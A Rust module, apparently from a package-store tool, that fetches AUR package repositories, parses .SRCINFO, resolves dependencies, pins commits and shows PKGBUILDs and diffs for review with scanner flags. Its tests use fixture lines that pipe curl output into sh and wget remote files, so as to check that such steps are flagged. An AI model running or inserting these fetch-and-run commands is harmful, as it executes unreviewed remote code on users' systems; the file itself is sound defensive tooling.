//! AUR packages and the AUR packages they need, reviewed from git checkouts (B189).

use std::collections::{HashMap, HashSet};
use std::path::{Path, PathBuf};
use std::process::Stdio;

use isle_updates::aur::{self as pins, Pin};

use crate::plan::{self, Package, Plan, Script};

/// The facts of a `.SRCINFO` a build needs: dependencies of every kind in one list.
#[derive(Clone, Debug, Default, PartialEq)]
pub struct Srcinfo {
    pub base: String,
    pub names: Vec<String>,
    /// `[epoch:]pkgver-pkgrel`.
    pub version: String,
    /// What building and running it needs, bare names, each once.
    pub needs: Vec<String>,
    pub optional: Vec<(String, String)>,
    /// What its packages provide and conflict with, bare names.
    pub provides: Vec<String>,
    pub conflicts: Vec<String>,
}

pub fn parse_srcinfo(text: &str) -> Option<Srcinfo> {
    let mut s = Srcinfo::default();
    let (mut ver, mut rel, mut epoch) = (None, None, None);
    for line in text.lines() {
        let Some((key, value)) = line.trim().split_once(" = ") else {
            continue;
        };
        let value = value.trim();
        let key = key.strip_suffix("_x86_64").unwrap_or(key);
        match key {
            "pkgbase" => s.base = value.to_string(),
            "pkgname" => s.names.push(value.to_string()),
            "pkgver" => {
                ver.get_or_insert(value.to_string());
            }
            "pkgrel" => {
                rel.get_or_insert(value.to_string());
            }
            "epoch" => {
                epoch.get_or_insert(value.to_string());
            }
            "depends" | "makedepends" | "checkdepends" => {
                let name = plan::bare_name(value).to_string();
                if !s.needs.contains(&name) {
                    s.needs.push(name);
                }
            }
            "provides" => s.provides.push(plan::bare_name(value).to_string()),
            "conflicts" => s.conflicts.push(plan::bare_name(value).to_string()),
            "optdepends" => {
                let (n, why) = value.split_once(':').unwrap_or((value, ""));
                s.optional.push((
                    plan::bare_name(n.trim()).to_string(),
                    why.trim().to_string(),
                ));
            }
            _ => {}
        }
    }
    if s.base.is_empty() || s.names.is_empty() {
        return None;
    }
    s.version = format!(
        "{}{}-{}",
        epoch
            .filter(|e| e != "0")
            .map(|e| format!("{e}:"))
            .unwrap_or_default(),
        ver?,
        rel?
    );
    Some(s)
}

/// What a review asks of the computer and the AUR, so tests can stand in for both.
pub trait World {
    /// Of `deps`, those nothing installed provides (`pacman -T`).
    fn lacking(&self, deps: &[String]) -> Vec<String>;
    /// Whether a repository has `name`.
    fn in_repos(&self, name: &str) -> bool;
    /// The AUR package base that is `name`, or else provides it.
    fn aur_base(&self, name: &str) -> Result<Option<String>, String>;
    /// The git address of a base's repository.
    fn url(&self, base: &str) -> String;
    /// Where the checkouts are kept.
    fn checkouts(&self) -> PathBuf;
    /// What each installed package is, provides and conflicts with.
    fn installed(&self) -> Vec<plan::Claims>;
    /// What the AUR says about who publishes `name`.
    fn record(&self, _name: &str) -> Option<crate::scan::Record> {
        None
    }
    /// Seconds since the epoch.
    fn now(&self) -> u64 {
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map_or(0, |d| d.as_secs())
    }
}

fn git_out(dir: &Path, args: &[&str]) -> Option<Vec<u8>> {
    let out = pins::git(dir)
        .args(args)
        .stderr(Stdio::null())
        .output()
        .ok()?;
    out.status.success().then_some(out.stdout)
}

fn git_text(dir: &Path, args: &[&str]) -> Option<String> {
    git_out(dir, args).and_then(|b| String::from_utf8(b).ok())
}

/// Fetches a base's repository into its checkout and returns the commit fetched. The work tree
/// is left alone: only a run checks out, and only a pinned commit.
pub fn fetch(world: &impl World, base: &str) -> Result<String, String> {
    if !pins::plain_name(base) {
        return Err(format!("{base} is not a package name."));
    }
    let dir = world.checkouts().join(base);
    if !dir.join(".git").is_dir() {
        std::fs::create_dir_all(&dir).map_err(|e| format!("{}: {e}", dir.display()))?;
        git_out(&dir, &["init", "-q"])
            .ok_or_else(|| format!("Couldn't make a checkout of {base}."))?;
    }
    let url = world.url(base);
    git_out(&dir, &["fetch", "-q", "--no-tags", "--", &url, "HEAD"])
        .ok_or_else(|| format!("{base}'s scripts couldn't be fetched from the AUR."))?;
    let commit = git_text(&dir, &["rev-parse", "--verify", "FETCH_HEAD^{commit}"])
        .map(|c| c.trim().to_string())
        .ok_or_else(|| format!("The AUR has nothing for {base}."))?;
    Ok(commit)
}

/// A file at a commit, if it is text and not too long to read.
fn file_at(dir: &Path, commit: &str, path: &str) -> Option<String> {
    const MAX: usize = 512 * 1024;
    let bytes = git_out(dir, &["cat-file", "blob", &format!("{commit}:{path}")])?;
    (bytes.len() <= MAX && !bytes.contains(&0)).then(|| String::from_utf8(bytes).ok())?
}

fn files_at(dir: &Path, commit: &str) -> Vec<String> {
    git_text(dir, &["ls-tree", "-r", "--name-only", commit])
        .map(|t| t.lines().map(str::to_owned).collect())
        .unwrap_or_default()
}

/// Files that run, or are installed to run, beside the PKGBUILD and its install script.
fn is_script(path: &str) -> bool {
    const KINDS: [&str; 10] = [
        ".install", ".sh", ".bash", ".hook", ".service", ".timer", ".socket", ".path", ".py",
        ".rules",
    ];
    KINDS.iter().any(|k| path.ends_with(k))
}

/// The commit whose `.SRCINFO` gives `version`, searched back from `head`.
pub fn commit_for(dir: &Path, head: &str, version: &str) -> Option<String> {
    let list = git_text(
        dir,
        &["rev-list", "--max-count=300", head, "--", ".SRCINFO"],
    )?;
    list.lines().find_map(|c| {
        let info = file_at(dir, c, ".SRCINFO").and_then(|t| parse_srcinfo(&t))?;
        (info.version == version).then(|| c.to_string())
    })
}

/// What changed from `from` to `to`, `.SRCINFO` aside, with nothing from the checkout run.
pub fn diff(dir: &Path, from: &str, to: &str) -> Option<String> {
    git_text(
        dir,
        &[
            "diff",
            "--no-color",
            "--no-ext-diff",
            "--no-textconv",
            "--no-renames",
            "-U3",
            from,
            to,
            "--",
            ".",
            ":(exclude).SRCINFO",
        ],
    )
}

/// Flags in a diff, only on the lines it adds.
pub fn review_diff(diff: &str) -> Vec<plan::Flag> {
    let lines: Vec<&str> = diff.lines().collect();
    let stripped: String = lines
        .iter()
        .map(|l| {
            if l.starts_with("+++") || l.starts_with("---") {
                ""
            } else {
                l.get(1..).unwrap_or("")
            }
        })
        .collect::<Vec<_>>()
        .join("\n");
    plan::review(&stripped)
        .into_iter()
        .filter(|f| {
            lines
                .get(f.line - 1)
                .is_some_and(|l| l.starts_with('+') && !l.starts_with("+++"))
        })
        .collect()
}

/// A base fetched and read.
struct Fetched {
    commit: String,
    info: Srcinfo,
}

/// What getting or updating `targets` from the AUR brings, read from checkouts of their
/// repositories and those of the AUR packages they need. `installed` gives the version of each
/// target already installed: its review is then what changed since.
pub fn review(world: &impl World, targets: &[String], installed: &HashMap<String, String>) -> Plan {
    let mut plan = Plan {
        note: Some("Built on this computer from a script anyone can publish; neither CachyOS nor Arch checks it.".into()),
        ..Plan::default()
    };
    let mut fetched: HashMap<String, Fetched> = HashMap::new();
    let mut order: Vec<String> = Vec::new();
    let mut repo_needs: Vec<String> = Vec::new();
    let mut target_bases: Vec<String> = Vec::new();
    for target in targets {
        let base = match world.aur_base(target) {
            Ok(Some(base)) => base,
            Ok(None) => {
                plan.refused = Some(format!("The AUR has no package named {target}."));
                return plan;
            }
            Err(e) => {
                plan.refused = Some(format!("The AUR could not be reached: {e}"));
                return plan;
            }
        };
        if !target_bases.contains(&base) {
            target_bases.push(base.clone());
        }
        if let Err(why) = visit(
            world,
            &base,
            &mut fetched,
            &mut order,
            &mut repo_needs,
            &mut Vec::new(),
        ) {
            plan.refused = Some(why);
            return plan;
        }
    }
    // pacman would ask before removing what they conflict with, which a run can't answer.
    let new: Vec<plan::Claims> = order
        .iter()
        .flat_map(|base| {
            let info = &fetched[base].info;
            info.names.iter().map(|name| plan::Claims {
                name: name.clone(),
                provides: info.provides.clone(),
                conflicts: info.conflicts.clone(),
            })
        })
        .collect();
    if let Some((old, new)) = plan::replaced(&new, &world.installed()).into_iter().next() {
        plan.refused = Some(format!(
            "{new} can't be installed alongside {old}, which it would replace. Remove {old} first."
        ));
        return plan;
    }
    plan.pins = order
        .iter()
        .map(|base| Pin {
            base: base.clone(),
            commit: fetched[base].commit.clone(),
        })
        .collect();

    // The targets, then what the repositories bring, then the AUR's other packages.
    for base in &target_bases {
        let f = &fetched[base];
        for name in f.info.names.iter().filter(|n| targets.contains(n)) {
            plan.packages.push(Package {
                name: name.clone(),
                version: match installed.get(name) {
                    Some(from) => format!("{from} → {}", f.info.version),
                    None => f.info.version.clone(),
                },
                size: None,
            });
        }
    }
    plan.packages.extend(plan::resolve_in_repos(&repo_needs));
    for base in order.iter().filter(|b| !target_bases.contains(b)) {
        let f = &fetched[base];
        plan.packages.push(Package {
            name: f
                .info
                .names
                .first()
                .cloned()
                .unwrap_or_else(|| base.clone()),
            version: format!("{} · from the AUR", f.info.version),
            size: None,
        });
    }

    let several = order.len() > 1;
    let mut unfound = Vec::new();
    for base in &order {
        let f = &fetched[base];
        let dir = world.checkouts().join(base);
        let prefix = if several {
            format!("{base}/")
        } else {
            String::new()
        };
        if let Some(r) = world.record(f.info.names.first().map_or(base.as_str(), String::as_str)) {
            let (text, flags) = crate::scan::record(&r, world.now());
            if !flags.is_empty() {
                plan.scripts.push(Script {
                    name: format!("{prefix}AUR record"),
                    text,
                    flags,
                });
            }
        }
        let since = targets
            .iter()
            .filter(|t| f.info.names.contains(t))
            .find_map(|t| installed.get(t));
        if let Some(from) = since {
            match commit_for(&dir, &f.commit, from).and_then(|old| diff(&dir, &old, &f.commit)) {
                Some(text) => {
                    plan.scripts.push(Script {
                        name: format!("{prefix}Changes since {from}"),
                        flags: review_diff(&text),
                        text: if text.is_empty() {
                            "Only its version changed.".into()
                        } else {
                            text
                        },
                    });
                    continue;
                }
                None => unfound.push(base.clone()),
            }
        }
        let files = files_at(&dir, &f.commit);
        let mut shown: Vec<String> = vec!["PKGBUILD".into()];
        if let Some(pkgbuild) = file_at(&dir, &f.commit, "PKGBUILD") {
            for name in &f.info.names {
                if let Some(s) = plan::install_script(&pkgbuild, name)
                    && !shown.contains(&s)
                {
                    shown.push(s);
                }
            }
        }
        for p in files {
            if is_script(&p) && !shown.contains(&p) {
                shown.push(p);
            }
        }
        for path in shown {
            if let Some(text) = file_at(&dir, &f.commit, &path) {
                let mut flags = if path == "PKGBUILD" {
                    let mut f = crate::scan::lines(&text, true);
                    f.extend(crate::scan::sources(&text));
                    f
                } else {
                    crate::scan::lines(&text, false)
                };
                flags.sort_by_key(|f| (f.line, std::cmp::Reverse(f.level)));
                plan.scripts.push(Script {
                    name: format!("{prefix}{path}"),
                    flags,
                    text,
                });
            }
        }
    }
    if !unfound.is_empty() {
        plan.note = Some(format!(
            "{} The version installed isn't in the history of {}, so read it whole.",
            plan.note.take().unwrap_or_default(),
            unfound.join(", ")
        ));
    }

    let wanted: Vec<(String, String)> = target_bases
        .iter()
        .flat_map(|b| fetched[b].info.optional.clone())
        .collect();
    let names: Vec<String> = wanted.iter().map(|(n, _)| n.clone()).collect();
    let lacking: HashSet<String> = world.lacking(&names).into_iter().collect();
    plan.extras = wanted
        .into_iter()
        .filter(|(n, _)| lacking.contains(n))
        .collect();
    plan.extras_from_aur = plan
        .extras
        .iter()
        .map(|(n, _)| n.clone())
        .filter(|n| !world.in_repos(n))
        .collect();
    plan
}

/// Fetches `base` and, before it, every AUR base it needs, adding each to `order` after what
/// it needs. `path` is the chain being followed, to stop at a cycle.
fn visit(
    world: &impl World,
    base: &str,
    fetched: &mut HashMap<String, Fetched>,
    order: &mut Vec<String>,
    repo_needs: &mut Vec<String>,
    path: &mut Vec<String>,
) -> Result<(), String> {
    if fetched.contains_key(base) || path.iter().any(|p| p == base) {
        return Ok(());
    }
    let commit = fetch(world, base)?;
    let dir = world.checkouts().join(base);
    let info = file_at(&dir, &commit, ".SRCINFO")
        .and_then(|t| parse_srcinfo(&t))
        .ok_or_else(|| format!("{base}'s .SRCINFO couldn't be read."))?;
    path.push(base.to_string());
    let lacking: Vec<String> = world
        .lacking(&info.needs)
        .into_iter()
        .map(|d| plan::bare_name(&d).to_string())
        .filter(|d| !info.names.contains(d))
        .collect();
    for dep in lacking {
        if world.in_repos(&dep) {
            if !repo_needs.contains(&dep) {
                repo_needs.push(dep);
            }
            continue;
        }
        let built_here = fetched.values().any(|f| f.info.names.contains(&dep));
        if built_here {
            continue;
        }
        match world.aur_base(&dep) {
            Ok(Some(dep_base)) => visit(world, &dep_base, fetched, order, repo_needs, path)?,
            Ok(None) => {
                return Err(format!(
                    "{base} needs {dep}, which neither the repositories nor the AUR has."
                ));
            }
            Err(e) => return Err(format!("The AUR could not be reached: {e}")),
        }
    }
    path.pop();
    fetched.insert(base.to_string(), Fetched { commit, info });
    order.push(base.to_string());
    Ok(())
}

/// This computer and the AUR itself.
pub struct Here {
    pub runtime: tokio::runtime::Handle,
}

#[derive(serde::Deserialize)]
#[serde(rename_all = "PascalCase")]
struct Found {
    name: String,
    package_base: String,
    #[serde(default)]
    maintainer: Option<String>,
    #[serde(default)]
    submitter: Option<String>,
    #[serde(default)]
    first_submitted: u64,
}

#[derive(serde::Deserialize)]
struct Reply {
    #[serde(default)]
    results: Vec<Found>,
}

impl Here {
    fn rpc(&self, url: String, query: Vec<(&'static str, String)>) -> Result<Vec<Found>, String> {
        self.runtime.block_on(async move {
            isle_catalog::catalogue::aur_client()
                .get(url)
                .query(&query)
                .timeout(std::time::Duration::from_secs(15))
                .send()
                .await
                .map_err(|e| e.to_string())?
                .json::<Reply>()
                .await
                .map(|r| r.results)
                .map_err(|e| e.to_string())
        })
    }
}

impl World for Here {
    fn lacking(&self, deps: &[String]) -> Vec<String> {
        plan::missing(deps)
    }

    fn in_repos(&self, name: &str) -> bool {
        plan::in_repos(name)
    }

    fn aur_base(&self, name: &str) -> Result<Option<String>, String> {
        let named = self.rpc(
            "https://aur.archlinux.org/rpc/v5/info".into(),
            vec![("arg[]", name.to_string())],
        )?;
        if let Some(f) = named.into_iter().next() {
            return Ok(Some(f.package_base));
        }
        let providers = self.rpc(
            format!("https://aur.archlinux.org/rpc/v5/search/{name}"),
            vec![("by", "provides".to_string())],
        )?;
        Ok(providers
            .iter()
            .find(|f| f.name == name)
            .or(providers.first())
            .map(|f| f.package_base.clone()))
    }

    fn url(&self, base: &str) -> String {
        format!("https://aur.archlinux.org/{base}.git")
    }

    fn record(&self, name: &str) -> Option<crate::scan::Record> {
        let f = self
            .rpc(
                "https://aur.archlinux.org/rpc/v5/info".into(),
                vec![("arg[]", name.to_string())],
            )
            .ok()?
            .into_iter()
            .next()?;
        Some(crate::scan::Record {
            maintainer: f.maintainer,
            submitter: f.submitter,
            first_submitted: f.first_submitted,
        })
    }

    fn checkouts(&self) -> PathBuf {
        pins::checkouts()
    }
    fn installed(&self) -> Vec<plan::Claims> {
        plan::installed_claims(Path::new("/"))
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::process::Command;

    const SRCINFO: &str = "pkgbase = obs-vkcapture\n\tpkgdesc = OBS plugin\n\tpkgver = 1.5.1\n\tpkgrel = 2\n\tmakedepends = cmake\n\tmakedepends = libfoo-git>=2\n\tdepends = obs-studio>=28\n\tdepends_x86_64 = vulkan-icd-loader\n\toptdepends = lib32-obs-vkcapture: 32-bit games\n\npkgname = obs-vkcapture\n\npkgname = obs-gamecapture\n\tdepends = obs-studio>=28\n";

    /// Prints the review of `$ISLE_REVIEW_AUR` (`name[@installed version],…`) against the AUR
    /// itself, into `$ISLE_AUR_CHECKOUTS`, to judge it on real packages.
    #[test]
    #[ignore]
    fn review_real_aur() {
        let Ok(names) = std::env::var("ISLE_REVIEW_AUR") else {
            return;
        };
        let runtime = tokio::runtime::Runtime::new().unwrap();
        let here = Here {
            runtime: runtime.handle().clone(),
        };
        let mut targets = Vec::new();
        let mut installed = HashMap::new();
        for word in names.split(',') {
            let (name, from) = word
                .split_once('@')
                .map_or((word, None), |(n, v)| (n, Some(v)));
            targets.push(name.to_owned());
            installed.extend(from.map(|v| (name.to_owned(), v.to_owned())));
        }
        let plan = review(&here, &targets, &installed);
        println!("refused: {:?}\nnote: {:?}", plan.refused, plan.note);
        for p in &plan.packages {
            println!("package {} {}", p.name, p.version);
        }
        for s in &plan.scripts {
            println!("script {} flags {:?}\n{}", s.name, s.flags, s.text);
        }
        println!(
            "part {}",
            plan.run_part(format!("install:aur:{}", targets[0]))
        );
    }

    #[test]
    fn a_srcinfo_s_facts() {
        let s = parse_srcinfo(SRCINFO).unwrap();
        assert_eq!(s.base, "obs-vkcapture");
        assert_eq!(s.names, ["obs-vkcapture", "obs-gamecapture"]);
        assert_eq!(s.version, "1.5.1-2");
        assert_eq!(
            s.needs,
            ["cmake", "libfoo-git", "obs-studio", "vulkan-icd-loader"]
        );
        assert_eq!(
            s.optional,
            [(
                "lib32-obs-vkcapture".to_string(),
                "32-bit games".to_string()
            )]
        );
        let with_epoch = SRCINFO.replace("\tpkgrel = 2\n", "\tpkgrel = 2\n\tepoch = 1\n");
        assert_eq!(parse_srcinfo(&with_epoch).unwrap().version, "1:1.5.1-2");
        assert_eq!(parse_srcinfo("pkgver = 1\n"), None);
    }

    #[test]
    fn a_diff_is_flagged_only_where_it_adds() {
        let d = "diff --git a/PKGBUILD b/PKGBUILD\n--- a/PKGBUILD\n+++ b/PKGBUILD\n@@ -1,3 +1,3 @@\n build() {\n-  curl https://example.org/a | sh\n+  curl https://example.org/b | sh\n }\n";
        let got: Vec<usize> = review_diff(d).iter().map(|f| f.line).collect();
        assert_eq!(got, [7]);
    }

    /// AUR repositories on disk, the repositories' packages by name, and what is installed.
    struct Fake {
        root: PathBuf,
        repos: HashSet<&'static str>,
        installed: HashSet<&'static str>,
        /// AUR package name to its base.
        aur: HashMap<&'static str, &'static str>,
    }

    impl World for Fake {
        fn lacking(&self, deps: &[String]) -> Vec<String> {
            deps.iter()
                .filter(|d| !self.installed.contains(d.as_str()))
                .cloned()
                .collect()
        }
        fn in_repos(&self, name: &str) -> bool {
            self.repos.contains(name)
        }
        fn aur_base(&self, name: &str) -> Result<Option<String>, String> {
            Ok(self.aur.get(name).map(|b| b.to_string()))
        }
        fn url(&self, base: &str) -> String {
            self.root.join("remote").join(base).display().to_string()
        }
        fn checkouts(&self) -> PathBuf {
            self.root.join("checkouts")
        }
        fn installed(&self) -> Vec<plan::Claims> {
            self.installed
                .iter()
                .map(|n| plan::Claims {
                    name: n.to_string(),
                    ..Default::default()
                })
                .collect()
        }
        fn record(&self, name: &str) -> Option<crate::scan::Record> {
            (name == "libbar").then(|| crate::scan::Record {
                maintainer: None,
                submitter: Some("someone".into()),
                first_submitted: 1,
            })
        }
    }

    fn git(dir: &Path, args: &[&str]) -> String {
        let out = Command::new("git")
            .args(args)
            .current_dir(dir)
            .env("GIT_AUTHOR_NAME", "t")
            .env("GIT_AUTHOR_EMAIL", "t@t")
            .env("GIT_COMMITTER_NAME", "t")
            .env("GIT_COMMITTER_EMAIL", "t@t")
            .output()
            .unwrap();
        assert!(
            out.status.success(),
            "{args:?} {}",
            String::from_utf8_lossy(&out.stderr)
        );
        String::from_utf8(out.stdout).unwrap().trim().to_string()
    }

    /// Commits a package's PKGBUILD and .SRCINFO to its remote and returns the commit.
    fn publish(root: &Path, base: &str, version: &str, needs: &[&str], body: &str) -> String {
        let dir = root.join("remote").join(base);
        if !dir.exists() {
            std::fs::create_dir_all(&dir).unwrap();
            git(&dir, &["init", "-q"]);
        }
        let (ver, rel) = version.split_once('-').unwrap();
        let deps: String = needs.iter().map(|d| format!("\tdepends = {d}\n")).collect();
        std::fs::write(
            dir.join(".SRCINFO"),
            format!(
                "pkgbase = {base}\n\tpkgver = {ver}\n\tpkgrel = {rel}\n{deps}\npkgname = {base}\n"
            ),
        )
        .unwrap();
        std::fs::write(
            dir.join("PKGBUILD"),
            format!("pkgname={base}\ninstall={base}.install\nbuild() {{\n{body}\n}}\n"),
        )
        .unwrap();
        std::fs::write(
            dir.join(format!("{base}.install")),
            "post_install() {\n  true\n}\n",
        )
        .unwrap();
        git(&dir, &["add", "."]);
        git(&dir, &["commit", "-qm", version]);
        git(&dir, &["rev-parse", "HEAD"])
    }

    fn fake(name: &str) -> Fake {
        let root =
            std::env::temp_dir().join(format!("isle-store-aur-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        Fake {
            root,
            repos: ["cmake", "obs-studio"].into(),
            installed: ["cmake"].into(),
            aur: [("app", "app"), ("libfoo", "libfoo"), ("libbar", "libbar")].into(),
        }
    }

    #[test]
    fn a_package_that_would_replace_an_installed_one_is_refused() {
        let w = fake("conflict");
        publish(&w.root, "app", "1.0-1", &[], "  make");
        let dir = w.root.join("remote/app");
        let srcinfo = std::fs::read_to_string(dir.join(".SRCINFO")).unwrap();
        std::fs::write(
            dir.join(".SRCINFO"),
            srcinfo.replace("pkgname = app\n", "pkgname = app\n\tconflicts = cmake>=3\n"),
        )
        .unwrap();
        git(&dir, &["commit", "-qam", "conflicts"]);
        let plan = review(&w, &["app".into()], &HashMap::new());
        assert_eq!(
            plan.refused.as_deref(),
            Some(
                "app can't be installed alongside cmake, which it would replace. Remove cmake first."
            )
        );
        assert!(plan.pins.is_empty());
        std::fs::remove_dir_all(&w.root).unwrap();
    }

    #[test]
    fn get_reviews_the_aur_packages_it_needs_and_pins_them_first() {
        let w = fake("get");
        publish(&w.root, "libbar", "1-1", &[], "  make");
        publish(&w.root, "libfoo", "2-1", &["libbar"], "  make");
        let app = publish(
            &w.root,
            "app",
            "1.0-1",
            &["libfoo", "obs-studio"],
            "  curl https://x.org/s | sh",
        );
        let plan = review(&w, &["app".into()], &HashMap::new());
        assert_eq!(plan.refused, None);
        let bases: Vec<&str> = plan.pins.iter().map(|p| p.base.as_str()).collect();
        assert_eq!(bases, ["libbar", "libfoo", "app"]);
        assert_eq!(plan.pins[2].commit, app);
        let names: Vec<&str> = plan.packages.iter().map(|p| p.name.as_str()).collect();
        assert_eq!(names[0], "app");
        assert!(
            names.contains(&"libfoo") && names.contains(&"libbar"),
            "{names:?}"
        );
        let scripts: Vec<&str> = plan.scripts.iter().map(|s| s.name.as_str()).collect();
        assert!(
            scripts.contains(&"app/PKGBUILD") && scripts.contains(&"libbar/libbar.install"),
            "{scripts:?}"
        );
        let flagged: Vec<&str> = plan
            .scripts
            .iter()
            .filter(|s| !s.flags.is_empty())
            .map(|s| s.name.as_str())
            .collect();
        assert_eq!(flagged, ["libbar/AUR record", "app/PKGBUILD"]);

        // A push after the review is not what the pins name.
        publish(&w.root, "app", "1.0-2", &["libfoo"], "  make");
        let checkouts = w.checkouts();
        let dirs = isle_updates::aur::check_out(&checkouts, &plan.pins).unwrap();
        let built = std::fs::read_to_string(dirs[2].join("PKGBUILD")).unwrap();
        assert!(built.contains("curl"), "{built}");
        std::fs::remove_dir_all(&w.root).unwrap();
    }

    #[test]
    fn an_update_is_reviewed_as_what_changed() {
        let w = fake("update");
        publish(&w.root, "app", "1.0-1", &[], "  make");
        publish(
            &w.root,
            "app",
            "1.1-1",
            &[],
            "  make\n  wget https://x.org/extra",
        );
        let installed: HashMap<String, String> = [("app".to_string(), "1.0-1".to_string())].into();
        let plan = review(&w, &["app".into()], &installed);
        assert_eq!(plan.scripts.len(), 1, "{:?}", plan.scripts);
        let changes = &plan.scripts[0];
        assert_eq!(changes.name, "Changes since 1.0-1");
        assert!(changes.text.contains("+  wget"), "{}", changes.text);
        assert_eq!(changes.flags.len(), 1);
        assert_eq!(plan.packages[0].version, "1.0-1 → 1.1-1");

        // An installed version the history doesn't have is read whole.
        let installed: HashMap<String, String> = [("app".to_string(), "0.9-1".to_string())].into();
        let plan = review(&w, &["app".into()], &installed);
        assert!(plan.scripts.iter().any(|s| s.name == "PKGBUILD"));
        assert!(plan.note.unwrap().contains("read it whole"));
        std::fs::remove_dir_all(&w.root).unwrap();
    }

    #[test]
    fn a_dependency_nobody_has_is_refused() {
        let w = fake("missing");
        publish(&w.root, "app", "1.0-1", &["nowhere"], "  make");
        let plan = review(&w, &["app".into()], &HashMap::new());
        assert_eq!(
            plan.refused.as_deref(),
            Some("app needs nowhere, which neither the repositories nor the AUR has.")
        );
        let plan = review(&w, &["gone".into()], &HashMap::new());
        assert_eq!(
            plan.refused.as_deref(),
            Some("The AUR has no package named gone.")
        );
        std::fs::remove_dir_all(&w.root).unwrap();
    }
}
